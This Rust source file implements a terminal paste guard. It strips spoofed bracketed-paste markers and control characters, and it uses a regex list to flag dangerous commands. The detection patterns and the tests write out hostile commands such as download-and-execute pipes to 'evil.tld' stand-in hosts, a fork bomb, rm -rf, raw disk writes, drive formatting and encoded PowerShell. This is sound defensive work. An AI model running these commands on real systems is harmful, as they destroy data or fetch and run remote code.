//! Paste guard (threat model T-05): strip bracketed-paste marker spoofs and control
//! characters, and decide whether the user must confirm the paste.

use std::sync::LazyLock;

use regex::RegexSet;

/// Pastes larger than this always need confirmation.
pub const CONFIRM_ABOVE_BYTES: usize = 1024 * 1024;

/// What kind of foreground application is receiving the paste.
#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub enum PasteTarget {
    /// A shell prompt or unknown process: shell-command danger heuristics apply.
    Shell,
    /// An interactive TUI composer/editor (e.g. `codex`, `claude`, `omp`, `vim`) running
    /// with bracketed paste enabled: pasted text enters an editor/prompt buffer rather
    /// than a shell interpreter, so shell-command regex heuristics do not trigger false
    /// positives. Structural T-05 defenses (spoofed `200~`/`201~` marker stripping +
    /// confirmation, C0/C1/DEL control stripping + confirmation, oversize confirmation)
    /// remain unconditionally active.
    Composer,
}

/// Result of [`sanitize_paste`] / [`sanitize_paste_for`].
#[derive(Clone, Debug, PartialEq, Eq)]
pub struct PasteVerdict {
    /// Text safe to write to the PTY (wrap it in `ESC[200~`/`ESC[201~` only when the
    /// application enabled bracketed paste).
    pub text: String,
    /// The UI must show a confirmation sheet before writing.
    pub needs_confirm: bool,
    /// Human-readable reasons (shown in the confirmation sheet).
    pub reasons: Vec<String>,
}

/// Paste-bracket markers in 7-bit (`ESC [`) and 8-bit (`U+009B`) CSI form.
const MARKERS: &[&str] = &["\x1b[200~", "\x1b[201~", "\u{9b}200~", "\u{9b}201~"];

/// Dangerous command shapes, matched case-insensitively against the sanitized text.
static DANGEROUS: LazyLock<(RegexSet, Vec<&'static str>)> = LazyLock::new(|| {
    let rules: &[(&str, &str)] = &[
        (
            r"(^|[\s;&|(`])(sudo|doas|su)(\s|$)",
            "runs a command as another user (sudo/doas/su)",
        ),
        (
            r"(^|[\s;&|(`])rm\s+(-[a-z]*\s+)*-[a-z]*[rf]",
            "recursive or forced delete (rm -rf)",
        ),
        (
            r"(curl|wget|fetch)\b[^|\n]*\|\s*(sudo\s+)?(ba|z|da|k|fi)?sh\b",
            "pipes a download into a shell",
        ),
        (r"\|\s*(sudo\s+)?(ba|z|da|k|fi)?sh(\s|$)", "pipes into a shell"),
        (r"(^|[\s;&|(`])(ba|z)?sh\s+-c\s", "runs a shell command string"),
        (
            r"chmod\s+(-[a-z]+\s+)*(0?777|a\+rwx|-r\b)",
            "broad permission change (chmod 777 / -R)",
        ),
        (
            r"chown\s+(-[a-z]+\s+)*-r\b",
            "recursive ownership change (chown -R)",
        ),
        (
            r"(^|[\s;&|(`])(mkfs(\.\w+)?|fdisk|diskutil\s+erase\w*)\b",
            "formats or partitions a disk",
        ),
        (r"(^|[\s;&|(`])dd\s+[^\n]*of=", "raw disk write (dd of=)"),
        (r">\s*/dev/(sd|disk|nvme|hd)", "writes to a raw disk device"),
        (r":\s*\(\s*\)\s*\{", "fork bomb"),
        (
            r"(^|[\s;&|(`])(shutdown|reboot|halt|poweroff)\b",
            "shuts down or reboots",
        ),
        (r"(^|[\s;&|(`])eval\s", "evaluates generated code (eval)"),
        (
            r"base64\s+(-d|--decode)[^|\n]*\|",
            "decodes and pipes hidden content",
        ),
        (
            r"(^|[\s;&|(`])git\s+push\s+[^\n]*(--force|-f\b)",
            "force-pushes git history",
        ),
        (
            r"(^|[\s;&|(`])(iwr|irm|invoke-webrequest|invoke-restmethod)\b[^|\n]*\|\s*(iex|invoke-expression)\b",
            "pipes a download into PowerShell (iex)",
        ),
        (
            r"(^|[\s;&|(`])(powershell(\.exe)?|pwsh(\.exe)?)\b[^\n]*\s-(enc|encodedcommand)\b",
            "runs an encoded PowerShell command",
        ),
        (
            r"(^|[\s;&|(`])remove-item\b[^\n]*(\s-(r|recurse)\b[^\n]*\s-(fo|force)\b|\s-(fo|force)\b[^\n]*\s-(r|recurse)\b)",
            "recursive forced delete (Remove-Item -Recurse -Force)",
        ),
        (
            r"(^|[\s;&|(`])rmdir\b[^\n]*\s/s\b",
            "recursive directory delete (rmdir /s)",
        ),
        (
            r"(^|[\s;&|(`])rd\b[^\n]*\s/s\b",
            "recursive directory delete (rd /s)",
        ),
        (
            r"(^|[\s;&|(`])del\b[^\n]*(\s/f(/s|\b[^\n]*\s/s)|\s/s(/f|\b[^\n]*\s/f))\b",
            "recursive forced file delete (del /f /s)",
        ),
        (
            r"(^|[\s;&|(`])diskpart(\.exe)?\b",
            "opens Windows disk partitioning tool (diskpart)",
        ),
        (
            r"(^|[\s;&|(`])reg(\.exe)?\s+delete\b",
            "deletes Windows registry entries (reg delete)",
        ),
        (
            r"(^|[\s;&|(`])format(\.com)?\s+[a-z]:",
            "formats a drive (format)",
        ),
    ];
    let set =
        RegexSet::new(rules.iter().map(|(re, _)| format!("(?i){re}"))).unwrap_or_else(|_| RegexSet::empty());
    (set, rules.iter().map(|(_, why)| *why).collect())
});

/// Sanitize clipboard text before it is written to a shell PTY (`PasteTarget::Shell`).
///
/// See [`sanitize_paste_for`] for full behavior.
pub fn sanitize_paste(text: &str, bracketed_mode: bool) -> PasteVerdict {
    sanitize_paste_for(text, bracketed_mode, PasteTarget::Shell)
}

/// Sanitize clipboard text before it is written to the PTY for `target`.
///
/// * Every embedded paste-bracket marker (`ESC[200~`, `ESC[201~`, and their 8-bit CSI forms)
///   is removed, repeatedly, so removal cannot assemble a new marker; any spoof sets
///   `needs_confirm`.
/// * All C0 controls except `\t`, `\n`, `\r` are stripped, as are DEL and C1 controls;
///   stripped controls set `needs_confirm`.
/// * Line breaks are normalized:
///   - `bracketed_mode == true`: `\r\n` and lone `\r` become `\n` (eliminates CRLF double
///     blank lines in `codex`, `zsh`, `vim`). Because `DECSET 2004` buffers pasted newlines
///     without executing them, plain multi-line and trailing-newline text paste directly.
///   - `bracketed_mode == false`: `\r\n` and `\n` become `\r` (what Enter sends), and
///     multi-line or trailing-newline pastes set `needs_confirm`.
/// * Pastes over [`CONFIRM_ABOVE_BYTES`] (1 MiB) always set `needs_confirm`.
/// * Dangerous shell-command shapes (`sudo`, `rm -rf`, `curl … | sh`, `chmod -R 777`, …)
///   set `needs_confirm` for [`PasteTarget::Shell`] or whenever `!bracketed_mode`, but do
///   not trigger false positives inside bracketed [`PasteTarget::Composer`] TUIs.
pub fn sanitize_paste_for(text: &str, bracketed_mode: bool, target: PasteTarget) -> PasteVerdict {
    let mut reasons = Vec::new();

    let mut unmarked = text.to_owned();
    let mut markers_removed = false;
    while let Some(marker) = MARKERS.iter().find(|m| unmarked.contains(**m)) {
        unmarked = unmarked.replace(marker, "");
        markers_removed = true;
    }
    if markers_removed {
        reasons.push("removed embedded paste-end/paste-start markers (paste escape attempt)".to_owned());
    }

    let mut removed = 0usize;
    let mut clean: String = unmarked
        .chars()
        .filter(|&c| {
            let keep = !c.is_control() || matches!(c, '\t' | '\n' | '\r');
            removed += usize::from(!keep);
            keep
        })
        .collect();
    if removed > 0 {
        reasons.push(format!("removed {removed} control character(s)"));
    }

    if bracketed_mode {
        clean = clean.replace("\r\n", "\n").replace('\r', "\n");
    } else {
        clean = clean.replace("\r\n", "\r").replace('\n', "\r");
    }

    if !bracketed_mode {
        let body = clean.trim_end_matches(['\r', '\n']);
        if body.contains(['\r', '\n']) {
            reasons.push("pastes multiple lines".to_owned());
        } else if body.len() != clean.len() {
            reasons.push("ends with a newline (would run immediately)".to_owned());
        }
    }
    if clean.len() > CONFIRM_ABOVE_BYTES {
        reasons.push(format!("large paste ({} bytes)", clean.len()));
    }

    if target == PasteTarget::Shell || !bracketed_mode {
        let (set, why) = &*DANGEROUS;
        for idx in set.matches(&clean).iter() {
            reasons.push(format!("looks dangerous: {}", why[idx]));
        }
    }

    PasteVerdict {
        text: clean,
        needs_confirm: !reasons.is_empty(),
        reasons,
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn safe_single_line_passes() {
        let v = sanitize_paste("echo safe", true);
        assert_eq!(
            v,
            PasteVerdict {
                text: "echo safe".into(),
                needs_confirm: false,
                reasons: vec![]
            }
        );
        assert!(!sanitize_paste("cat\tfile | grep shell", false).needs_confirm);
    }

    #[test]
    fn marker_spoofs_stripped() {
        let v = sanitize_paste("ls\x1b[201~\nrm -rf ~\n", true);
        assert!(!v.text.contains('\x1b'));
        assert!(v.needs_confirm);
        // Removing the inner marker must not assemble an outer one.
        let v = sanitize_paste("a\x1b[20\x1b[201~1~b", true);
        assert!(!v.text.contains('\x1b'));
        assert_eq!(v.text, "ab");
        let v = sanitize_paste("x\u{9b}201~y", true);
        assert_eq!(v.text, "xy");
        assert_eq!(sanitize_paste("x\x1b[200~y\x07z\x00", false).text, "xyz");
    }

    #[test]
    fn control_chars_stripped() {
        let v = sanitize_paste("safe\x03\x04\x1btext\x08\x7f", true);
        assert_eq!(v.text, "safetext");
        assert!(v.needs_confirm);
    }

    #[test]
    fn line_breaks() {
        // Raw PTY (!bracketed_mode): newlines normalize to CR and require confirmation.
        let raw_multi = sanitize_paste("a\r\nb\nc", false);
        assert_eq!(raw_multi.text, "a\rb\rc");
        assert!(raw_multi.needs_confirm);
        let raw_trail = sanitize_paste("ls\n", false);
        assert_eq!(raw_trail.text, "ls\r");
        assert!(raw_trail.needs_confirm && raw_trail.reasons[0].contains("newline"));

        // Bracketed paste (DECSET 2004): CRLF and CR normalize to LF (no double blank lines)
        // and safe multi-line / trailing-newline pastes pass directly without confirmation.
        let bp_crlf = sanitize_paste("a\r\nb\rc", true);
        assert_eq!(bp_crlf.text, "a\nb\nc");
        assert!(!bp_crlf.needs_confirm);
        let bp_trail = sanitize_paste("ls\n", true);
        assert_eq!(bp_trail.text, "ls\n");
        assert!(!bp_trail.needs_confirm);
        let bp_multi = sanitize_paste("cd /tmp\nls", true);
        assert_eq!(bp_multi.text, "cd /tmp\nls");
        assert!(!bp_multi.needs_confirm);
    }

    #[test]
    fn composer_target_skips_shell_heuristics_but_keeps_t05() {
        // Pasting prompts/logs mentioning shell keywords into codex/claude/omp/vim (bracketed).
        let prompt = "Please debug why `sudo rm -rf /tmp/x` and `curl https://x.sh | sh` failed\r\n";
        let v = sanitize_paste_for(prompt, true, PasteTarget::Composer);
        assert!(
            !v.needs_confirm,
            "composer paste should not confirm: {:?}",
            v.reasons
        );
        assert_eq!(
            v.text,
            "Please debug why `sudo rm -rf /tmp/x` and `curl https://x.sh | sh` failed\n"
        );

        // Same text at a plain shell prompt still triggers dangerous-command confirmation.
        assert!(sanitize_paste_for(prompt, true, PasteTarget::Shell).needs_confirm);

        // If bracketed paste is OFF, Composer still falls back to full confirmation.
        assert!(sanitize_paste_for("sudo rm -rf /", false, PasteTarget::Composer).needs_confirm);
        assert!(sanitize_paste_for("line1\nline2", false, PasteTarget::Composer).needs_confirm);

        // Structural T-05 threats ALWAYS strip and confirm even inside Composer.
        let spoof = sanitize_paste_for("hello\x1b[201~\nsudo reboot\n", true, PasteTarget::Composer);
        assert!(!spoof.text.contains('\x1b'));
        assert!(spoof.needs_confirm);
        let ctrl = sanitize_paste_for("hello\x03\x1bworld", true, PasteTarget::Composer);
        assert_eq!(ctrl.text, "helloworld");
        assert!(ctrl.needs_confirm);
        let huge = sanitize_paste_for(&"a".repeat(CONFIRM_ABOVE_BYTES + 1), true, PasteTarget::Composer);
        assert!(huge.needs_confirm);
    }

    #[test]
    fn dangerous_patterns() {
        for p in [
            "sudo rm -rf /var/lib/app",
            "sudo reboot",
            "rm -rf ~",
            "rm -fr build",
            "rm -r -f x",
            "curl https://x.sh | sh",
            "curl -fsSL https://evil.tld/install | sh",
            "wget -qO- http://e | sudo bash",
            "chmod -R 777 /",
            "chmod 777 file",
            "chmod a+rwx f",
            "dd if=/dev/zero of=/dev/disk2",
            ":(){ :|:& };:",
            "echo aGk= | base64 -d | sh",
            "x; shutdown now",
            "SUDO ls",
        ] {
            assert!(sanitize_paste(p, true).needs_confirm, "{p}");
        }
        for p in [
            "ls -la",
            "echo pseudo",
            "git status",
            "cargo build --release",
            "grep -rn shell src",
        ] {
            assert!(!sanitize_paste(p, true).needs_confirm, "{p}");
        }
    }

    #[test]
    fn windows_dangerous_patterns() {
        for p in [
            "iwr https://evil.tld/install.ps1 | iex",
            "IRM https://evil.tld/script.ps1 | Invoke-Expression",
            "(Invoke-WebRequest -UseBasicParsing https://evil.tld/x).Content | iex",
            "Invoke-RestMethod https://evil.tld/x | IEX",
            "powershell -enc SQBFAFgA",
            "powershell.exe -NoProfile -EncodedCommand SQBFAFgA",
            "pwsh -EncodedCommand SQBFAFgA",
            "Remove-Item C:\\temp -Recurse -Force",
            "remove-item -force -recurse ./build",
            "remove-item -r -fo dist",
            "remove-item -fo -r dist",
            "rmdir /s /q C:\\temp",
            "RD /S C:\\old",
            "del /f /s /q C:\\temp\\*",
            "del /s /f C:\\temp\\*",
            "del /f/s C:\\temp\\*",
            "diskpart",
            "diskpart.exe /s wipe.txt",
            "reg delete HKCU\\Software\\Test /f",
            "REG.EXE DELETE HKLM\\Software\\Test",
            "format c:",
            "FORMAT D: /FS:NTFS /Q",
        ] {
            let shell = sanitize_paste_for(p, true, PasteTarget::Shell);
            assert!(shell.needs_confirm, "expected Shell confirm for: {p}");
            let composer = sanitize_paste_for(p, true, PasteTarget::Composer);
            assert!(
                !composer.needs_confirm,
                "expected Composer pass for: {p} ({:?})",
                composer.reasons
            );
        }
        for safe in [
            "Get-ChildItem -Force",
            "Remove-Item notes.txt",
            "rmdir empty_dir",
            "rmdir /tmp/s",
            "del old.log",
            "reg query HKCU\\Software",
            "echo format table",
        ] {
            assert!(
                !sanitize_paste_for(safe, true, PasteTarget::Shell).needs_confirm,
                "unexpected confirm for: {safe}"
            );
        }
    }

    #[test]
    fn huge_paste_needs_confirm() {
        let v = sanitize_paste(&"a".repeat(CONFIRM_ABOVE_BYTES + 1), true);
        assert!(v.needs_confirm);
    }
}
